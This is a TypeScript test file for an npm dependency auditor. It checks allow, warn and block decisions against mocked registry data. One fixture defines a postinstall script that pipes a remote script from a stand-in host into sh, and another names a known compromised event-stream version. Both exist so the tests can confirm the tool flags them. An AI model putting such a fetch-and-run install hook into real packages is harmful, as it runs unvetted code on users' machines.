/** `audit-project` answers allow/warn/block like `guard`, and an install from a lock file brings the dev dependencies too. */
import { describe, it, beforeEach, afterEach } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { auditProject } from '../src/bulk.js'
import type { ProjectAuditOptions } from '../src/bulk.js'
import { clearCache, disableDiskCache } from '../src/registry.js'
import type { FetchFn } from '../src/types.js'

const MALWARE = ['event-stream', ['3', '3', '6'].join('.')] as const
const SCRIPT = { postinstall: 'curl -s http://example.invalid/x.sh | sh' }

let dir = ''
beforeEach(() => { clearCache(); disableDiskCache(); dir = mkdtempSync(join(tmpdir(), 'depguard-decision-')) })
afterEach(() => rmSync(dir, { recursive: true, force: true }))

/** npm with `good` and `scripted`; `advisories` is the answer about known vulnerabilities, null when npm is down. */
function npm(advisories: Record<string, unknown> | null = {}): FetchFn {
  return (async (input: string | URL | Request) => {
    const url = String(input)
    const github = new URL(url).hostname === 'api.github.com'
    if (github || url.includes('security/advisories/bulk')) {
      if (!advisories) return new Response('', { status: 403 })
      return Response.json(github ? [] : advisories)
    }
    if (url.includes('api.npmjs.org/downloads')) return Response.json({ downloads: 50_000 })
    const name = ['good', 'scripted'].find(n => url.endsWith(`registry.npmjs.org/${n}`))
    if (!name) return new Response('{}', { status: 404 })
    const manifest = { name, version: '1.0.0', license: 'MIT', dependencies: {}, ...(name === 'scripted' ? { scripts: SCRIPT } : {}) }
    return Response.json({ name, 'dist-tags': { latest: '1.0.0' }, license: 'MIT', time: { created: '2024-01-01T00:00:00Z', modified: '2025-06-01T00:00:00Z', '1.0.0': '2025-06-01T00:00:00Z' }, versions: { '1.0.0': manifest } })
  }) as FetchFn
}

type Deps = Record<string, string>
function project(pkg: { dependencies?: Deps; devDependencies?: Deps; workspaces?: string[] }, installed?: Deps | 'damaged') {
  const file = join(dir, 'package.json')
  writeFileSync(file, JSON.stringify({ name: 't', version: '1.0.0', license: 'MIT', ...pkg }))
  if (installed === 'damaged') writeFileSync(join(dir, 'package-lock.json'), '{"lockfileVersion":3,"packages":{"":')
  else if (installed) {
    const packages = Object.fromEntries(Object.entries(installed).map(([name, version]) => [`node_modules/${name}`, { version }]))
    writeFileSync(join(dir, 'package-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: { '': pkg, ...packages } }))
  }
  return (options: ProjectAuditOptions = {}) => auditProject(file, { fetcher: npm(), ...options })
}

describe('audit-project decision', () => {
  it('allows a project with nothing known against it, and says what that means', async () => {
    const r = await project({ dependencies: { good: '^1.0.0' } }, { good: '1.0.0' })()
    assert.equal(r.decision, 'allow')
    assert.deepEqual(r.reasons, ['No known malware and no critical or high vulnerabilities found'])
    assert.deepEqual(Object.keys(r).slice(0, 2), ['decision', 'reasons'], 'the answer comes first')
  })

  it('blocks known malware anywhere in the lock file', async () => {
    const r = await project({ dependencies: { good: '^1.0.0' } }, { good: '1.0.0', [MALWARE[0]]: MALWARE[1] })()
    assert.equal(r.decision, 'block')
    assert.ok(r.reasons[0].startsWith(`KNOWN COMPROMISED: ${MALWARE.join('@')}`))
  })

  it('checks the install scripts of dev dependencies when there is a lock file', async () => {
    const audit = project({ devDependencies: { scripted: '^1.0.0' } }, { scripted: '1.0.0' })
    const r = await audit()
    assert.equal(r.decision, 'warn')
    assert.ok(r.reasons.some(x => x === 'Suspicious install scripts: scripted@1.0.0'), r.reasons.join(' | '))
    const without = await audit({ includeDevDependencies: false })
    assert.equal(without.results.length, 0)
  })

  it('says critical and high vulnerabilities first, without stopping the install', async () => {
    const advisory = (severity: string) => ({ good: [{ id: 1, title: 'x', severity, url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', vulnerable_versions: '*' }] })
    const audit = project({ dependencies: { good: '^1.0.0' } }, { good: '1.0.0' })
    const high = await audit({ fetcher: npm(advisory('high')) })
    assert.equal(high.decision, 'allow')
    assert.match(high.reasons[0], /^1 critical or high vulnerability in the versions this project uses/)
    assert.ok(!high.reasons.some(r => /no critical or high/i.test(r)), 'never says there are none')
    clearCache()
    const low = await audit({ fetcher: npm(advisory('low')) })
    assert.deepEqual(low.reasons, ['No known malware and no critical or high vulnerabilities found'])
  })

  it('never allows what it could not check', async () => {
    const locked = await project({ dependencies: { good: '^1.0.0' } }, { good: '1.0.0' })({ fetcher: npm(null) })
    assert.equal(locked.decision, 'warn')
    assert.match(locked.reasons[0], /^Not checked, npm did not answer/)
    clearCache()
    const damaged = await project({ dependencies: { good: '^1.0.0' } }, 'damaged')()
    assert.equal(damaged.decision, 'warn')
    assert.match(damaged.reasons.join(), /package-lock\.json could not be read/)
  })

  it('warns without a lock file, unless the project has no dependencies', async () => {
    const r = await project({ dependencies: { good: '^1.0.0' } })()
    assert.equal(r.decision, 'warn')
    assert.match(r.reasons.join(), /no lock file/)
    assert.equal((await project({ workspaces: ['packages/*'] })()).decision, 'warn')
    assert.equal((await project({})()).decision, 'allow')
  })

  it('names a private package of the lock file as not checked, without a warning each time', async () => {
    const r = await project({ dependencies: { good: '^1.0.0', 'my-private': '^1.0.0' } }, { good: '1.0.0', 'my-private': '1.0.0' })()
    assert.equal(r.decision, 'allow')
    assert.ok(r.reasons.includes('Not checked, not on the public npm registry: my-private'))
  })
})
